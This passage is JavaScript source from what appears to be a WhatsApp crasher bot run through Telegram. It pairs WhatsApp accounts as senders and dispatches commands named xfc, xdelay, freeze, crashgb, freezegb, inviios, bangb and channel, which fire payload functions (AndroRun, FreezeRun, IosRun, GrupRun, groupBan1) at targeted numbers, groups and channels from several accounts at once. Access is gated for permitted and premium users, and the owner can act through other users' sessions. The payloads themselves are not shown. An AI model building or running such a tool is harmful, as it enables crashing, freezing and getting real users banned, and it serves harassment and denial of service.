        if (isSubBot) return botError(ctx, "Main bot only.", "⚠️  NOT AVAILABLE");
        const myBots = getBotsForUser(uid);
        if (!myBots.length) return botError(ctx, "You have not deployed any nodes yet.", "⚠️  EMPTY");

        const { deployedBots } = await import("./deploy.js");
        const cells = [
          [
            { text: "Token",    is_header: true, align: "center", valign: "middle" },
            { text: "Owner ID", is_header: true, align: "center", valign: "middle" },
            { text: "Status",   is_header: true, align: "center", valign: "middle" },
          ],
        ];
        myBots.forEach((b) => {
          const masked = `${b.token.slice(0, 8)}...${b.token.slice(-4)}`;
          const status = deployedBots.has(b.token) ? "🟢 Online" : "🔴 Offline";
          cells.push([
            { text: masked,    align: "left", valign: "middle" },
            { text: b.ownerId, align: "left", valign: "middle" },
            { text: status,    align: "left", valign: "middle" },
          ]);
        });
        await sendSXTable(ctx, `🚀  ${BRANDING.name}  ·  MY NODES`, cells);
        break;
      }

      case "pair": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");

        const sessionKey   = getSessionKey(uid);
        const notifyTarget = isSubBot ? subBotOwnerId : uid;
        const number       = (args[0] || "").replace(/[^0-9]/g, "");
        if (!number) return botError(ctx, "Usage: /pair <628xxxxxxxx>", "⚠️  INVALID FORMAT");

        const current = getPairsForUser(sessionKey);
        if (current.includes(number)) return botError(ctx, "This number is already paired.");
        if (current.length >= MAX_PAIR_PER_USER)
          return botError(ctx, `Maximum ${MAX_PAIR_PER_USER} numbers allowed.`);
        if (pairingLocks.has(sessionKey))
          return botError(ctx,
            "Another pairing process is already running. Wait until it finishes or times out.",
            "⏳  IN PROGRESS");

        pairingLocks.add(sessionKey);
        const deleteMsg = async (msg) => {
          if (!msg?.message_id) return;
          await ctx.api.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {});
        };

        let statusMsg = await botReply(ctx, "⏳  PROCESSING", [["Status", "Generating pairing code..."]]);

        (async () => {
          try {
            const flixhx = await initWhatsappForNumber(
              bot, sessionKey, number, 0, notifyTarget, { forceNew: true },
            );
            await new Promise((r) => setTimeout(r, 3000));
            const code = await flixhx.requestPairingCode(number);

            await deleteMsg(statusMsg);

            const pairKeyboard = {
              inline_keyboard: [
                [{ text: "📋  Copy Code", copy_text: { text: code } }],
              ],
            };

            statusMsg = await botReply(
              ctx,
              `🔐  ${BRANDING.name}  ·  PAIRING`,
              [
                ["WhatsApp",  number],
                ["Pair Code", code],
                ["Action",    "Open WhatsApp › Linked Devices › Link a Device"],
                ["Step",      "Paste or type the code above when prompted"],
                ...(isSubBot
                  ? [["Type", "Shared — available to all premium users of this bot"]]
                  : []),
              ],
              pairKeyboard,
            );

            const connected = await waitUntilOpen(sessionKey, number, 90000);
            if (!connected) throw new Error("Timed out waiting for WhatsApp connection.");

            addPairNumber(sessionKey, number);
            await deleteMsg(statusMsg);
            await botSucces(ctx, `Number ${number} connected successfully.`, "✅  PAIRING SUCCESS");
          } catch (err) {
            log.error(err);
            await endWhatsappForNumber(sessionKey, number).catch(() => {});
            await deleteMsg(statusMsg);
            await botError(ctx, describeWhatsappError(err), "❌  PAIRING FAILED");
          } finally {
            pairingLocks.delete(sessionKey);
          }
        })().catch((err) => {
          log.error(err);
          pairingLocks.delete(sessionKey);
        });
        break;
      }

      case "delpair": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        const sessionKey = getSessionKey(uid);
        const number     = (args[0] || "").replace(/[^0-9]/g, "");
        if (!number) return botError(ctx, "Usage: /delpair <number>", "⚠️  INVALID FORMAT");

        const current = getPairsForUser(sessionKey);
        if (!current.includes(number))
          return botError(ctx,
            isSubBot ? "This number is not paired with this bot." : "This number is not paired with your account.");

        await endWhatsappForNumber(sessionKey, number);
        removePairNumber(sessionKey, number);
        await botSucces(ctx, `Session ${number} removed.`);
        break;
      }

      case "listpair": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");

        if (isSubBot) {
          const sessionKey = getSessionKey(uid);
          const numbers    = getPairsForUser(sessionKey);
          if (!numbers.length) return botError(ctx, "No numbers paired with this bot yet.", "⚠️  EMPTY");

          const cells = [
            [
              { text: "Number", is_header: true, align: "center", valign: "middle" },
              { text: "Status", is_header: true, align: "center", valign: "middle" },
            ],
          ];
          for (const number of numbers) {
            const client = getClient(sessionKey, number);
            cells.push([
              { text: number, align: "left", valign: "middle" },
              { text: client?.status === "open" ? "🟢 Online" : "🔴 Offline", align: "left", valign: "middle" },
            ]);
          }
          await sendSXTable(ctx, "📱  SHARED SESSION  ·  ALL USERS OF THIS BOT", cells);
          break;
        }

        const cells = [
          [
            { text: "User ID", is_header: true, align: "center", valign: "middle" },
            { text: "Number",  is_header: true, align: "center", valign: "middle" },
            { text: "Status",  is_header: true, align: "center", valign: "middle" },
          ],
        ];

        if (checkOwner(uid)) {
          for (const [userId, numbers] of Object.entries(getAllPairs())) {
            for (const number of numbers) {
              const client = getClient(userId, number);
              cells.push([
                { text: userId, align: "left", valign: "middle" },
                { text: number, align: "left", valign: "middle" },
                { text: client?.status === "open" ? "🟢 Online" : "🔴 Offline", align: "left", valign: "middle" },
              ]);
            }
          }
        } else {
          const numbers = getPairsForUser(uid);
          if (!numbers.length) return botError(ctx, "No numbers paired yet.", "⚠️  EMPTY");
          for (const number of numbers) {
            const client = getClient(uid, number);
            cells.push([
              { text: uid, align: "left", valign: "middle" },
              { text: number, align: "left", valign: "middle" },
              { text: client?.status === "open" ? "🟢 Online" : "🔴 Offline", align: "left", valign: "middle" },
            ]);
          }
        }
        await sendSXTable(ctx, `📱  ${BRANDING.name}  ·  SESSION LIST`, cells);
        break;
      }

      case "clearpair": {
        if (isSubBot) return botError(ctx, "Main bot only.", "⚠️  NOT AVAILABLE");
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");
        await clearAllSessions();
        clearAllPairs();
        await botSucces(ctx, "All WhatsApp sessions for all users have been removed.");
        break;
      }

      case "assender": {
        if (isSubBot)
          return botError(ctx, "Sub-bot sessions are shared — not needed here.", "⚠️  NOT AVAILABLE");
        if (!checkOwner(uid)) return botError(ctx, "Owner only.");

        const arg = (args[0] || "").trim();
        if (!arg) {
          const current = ownerActingAs.get(String(uid));
          if (!current)
            return botError(ctx,
              "You are using your own sender. Usage: /assender <user_id|token> or /assender off",
              "ℹ️  STATUS");
          return botSucces(ctx,
            `You are using ${describeAssenderTarget(current)}.\nUse /assender off to return to your own sender.`,
            "ℹ️  ACTING AS");
        }

        const target = normalizeAssenderTarget(arg);
        if (target.action === "off") {
          if (!ownerActingAs.has(String(uid))) return botError(ctx, "You are already using your own sender.");
          ownerActingAs.delete(String(uid));
          return botSucces(ctx, "Switched back to your own sender.", "✅  RESET");
        }
        if (target.action === "invalid")
          return botError(ctx, "Usage: /assender <user_id|token> or /assender off", "⚠️  INVALID FORMAT");

        const targetKey = target.targetKey;
        if (targetKey === String(uid)) return botError(ctx, "That is your own user ID — no change needed.");

        const targetSenders = getPairsForUser(targetKey);
        if (!targetSenders.length)
          return botError(ctx, `Target \`${targetKey}\` has no paired senders.`, "⚠️  EMPTY");

        ownerActingAs.set(String(uid), targetKey);
        await botSucces(ctx,
          `You are now using ${describeAssenderTarget(targetKey)} (${targetSenders.length} number(s)).\nUse /assender off to return to your own sender.`,
          "✅  ACTING AS ACTIVE");
        break;
      }

      case "testfunc": {
        await testfuncHandler(ctx, uid, args);
        break;
      }

      case "xfc": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.AndroRun(flixhx, target));
        break;
      }

      case "xxxfc": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travsssasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.AndroRun(flixhx, target));
        break;
      }       
            
      case "xdelay": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.DelayRun(flixhx, target));
        break;
      }

      case "xxfreeze": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travsssasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.FreezeRun(flixhx, target));
        break;
      }

      case "freeze": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.FreezeRun(flixhx, target));
        break;
      }

      case "com": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.albumbuggers2(flixhx, target));
        break;
      }
            
      case "ui": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.UIRun(flixhx, target));
        break;
      }

      case "inviios": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.IosRun(flixhx, target));
        break;
      }

      case "xxinviios": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travsssasRun(ctx, uid, args, command, "user", (flixhx, target) => travas.IosRun(flixhx, target));
        break;
      }

      case "bangb": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "group", (flixhx, target) => travas.groupBan1(flixhx, target));
        break;
      }

      case "crashgb": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "group", (flixhx, target) => travas.GrupRun(flixhx, target));
        break;
      }

      case "freezegb": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "group", (flixhx, target) => travas.GrupFreeze(flixhx, target));
        break;
      }

      case "channel": {
        if (!checkAccess(uid)) return botError(ctx, "You do not have access.");
        if (!await payloadGate(ctx, uid)) break;
        await travasRun(ctx, uid, args, command, "channel", (flixhx, target) => travas.ChRun(flixhx, target));
        break;
      }

      default:
        return;
    }
  });

  bot.on("callback_query:data", async (ctx) => {
    const data = ctx.callbackQuery.data;
    await ctx.answerCallbackQuery().catch(() => {});

    const handledByMenu = await menu.handleMenuCallback(ctx, data);
    if (handledByMenu) return;

    const uid = String(ctx.from.id);

    if (data.startsWith("sel_")) {
      const pending = pendingAction.get(uid);
      if (!pending) {
        await ctx.editMessageReplyMarkup({ reply_markup: { inline_keyboard: [] } }).catch(() => {});
        return botError(ctx, "This action session has expired.", "⏳  EXPIRED");
      }

      if (data.startsWith("sel_t_")) {
        const idx = parseInt(data.slice(6), 10);
        if (!Number.isInteger(idx) || idx < 0 || idx >= pending.sessions.length) return;

        const num = pending.sessions[idx];
        const client = getClient(pending.storageKey, num);
        if (!client?.flixhx || client.status !== "open") {
          return ctx.answerCallbackQuery({
            text: `⚠️ ${num} is offline`,
            show_alert: false,
          }).catch(() => {});
        }

        if (pending.selected.has(idx)) pending.selected.delete(idx);
        else                          pending.selected.add(idx);

        await ctx.editMessageReplyMarkup({
          reply_markup: buildPickerKeyboard(pending),
        }).catch(() => {});
        return;
      }

      if (data === "sel_ok") {
        if (!pending.selected.size) {
          return ctx.answerCallbackQuery({
            text: "⚠️ Select at least one sender first.",
            show_alert: false,
          }).catch(() => {});
        }
        const indices = [...pending.selected];
        const targets = indices.map((i) => pending.sessions[i]);
        pendingAction.delete(uid);
        await ctx.deleteMessage().catch(() => {});

        await sendDoneCard(ctx, {
          command: pending.command,
          target:  pending.target,
          type:    "multi",
          results: targets,
        });

        if (pending.kind === "testfunc") {
          for (const number of targets) {
            const client = getClient(pending.storageKey, number);
            if (client?.flixhx && client.status === "open") {
              runTestFunc(client.flixhx, pending.target, pending.testfunc).catch((err) => {
                log.error(`testfunc failed | ${number} | ${err.message}`);
              });
            }
          }
        } else {
          for (const number of targets) {
            const client = getClient(pending.storageKey, number);
            if (client?.flixhx && client.status === "open") {
              pending.func(client.flixhx, pending.target).catch((err) => {
                log.error(`Execution failed | ${pending.command} | ${describeWhatsappError(err)}`);
              });
            }
          }
        }
        return;
      }

      if (data === "sel_all") {
        const onlineIndices = pending.sessions
          .map((num, idx) => {
            const c = getClient(pending.storageKey, num);
            return c?.flixhx && c.status === "open" ? idx : -1;
          })
          .filter((i) => i >= 0);

        if (!onlineIndices.length) {
          return ctx.answerCallbackQuery({
            text: "⚠️ No online senders available.",
            show_alert: false,
          }).catch(() => {});
        }

        const targets = onlineIndices.map((i) => pending.sessions[i]);
        pendingAction.delete(uid);
        await ctx.deleteMessage().catch(() => {});

        await sendDoneCard(ctx, {
          command: pending.command,
          target:  pending.target,
          type:    "all",
          results: targets,
        });

        if (pending.kind === "testfunc") {
          for (const number of targets) {
            const client = getClient(pending.storageKey, number);
            if (client?.flixhx && client.status === "open") {
              runTestFunc(client.flixhx, pending.target, pending.testfunc).catch((err) => {
                log.error(`testfunc failed | ${number} | ${err.message}`);
              });
            }
          }
        } else {
          for (const number of targets) {
            const client = getClient(pending.storageKey, number);
            if (client?.flixhx && client.status === "open") {
              pending.func(client.flixhx, pending.target).catch((err) => {
                log.error(`Execution failed | ${pending.command} | ${describeWhatsappError(err)}`);
              });
            }
          }
        }
        return;
      }

      if (data === "sel_cancel") {
        pendingAction.delete(uid);
        await ctx.deleteMessage().catch(() => {});
        await botSucces(ctx, "Selection cancelled.");
        return;
      }

      return;
    }

    if (data.startsWith("action_")) {
      const pending = pendingAction.get(uid);
      if (!pending) return botError(ctx, "This action session has expired.");

      const picked     = data.replace("action_", "");
      const storageKey = pending.storageKey || uid;
      pendingAction.delete(uid);
      await ctx.deleteMessage().catch(() => {});

      const targets = picked === "all" ? getPairsForUser(storageKey) : [picked];

      await sendDoneCard(ctx, {
        command: pending.command,
        target:  pending.target,
        type:    "all",
        results: targets,
      });

      targets.forEach((number) => {
        const client = getClient(storageKey, number);
        if (client?.flixhx && client.status === "open") {
          pending.func(client.flixhx, pending.target).catch((err) => {
            log.error(`Execution failed | ${pending.command} | ${describeWhatsappError(err)}`);
          });
        }
      });
      return;
    }
  });

  bot.catch((err) => {
    const label = isSubBot ? `Sub-node (${subBotOwnerId})` : "Master node";
    log.error(`${label} error: ${err.message}`);
  });
}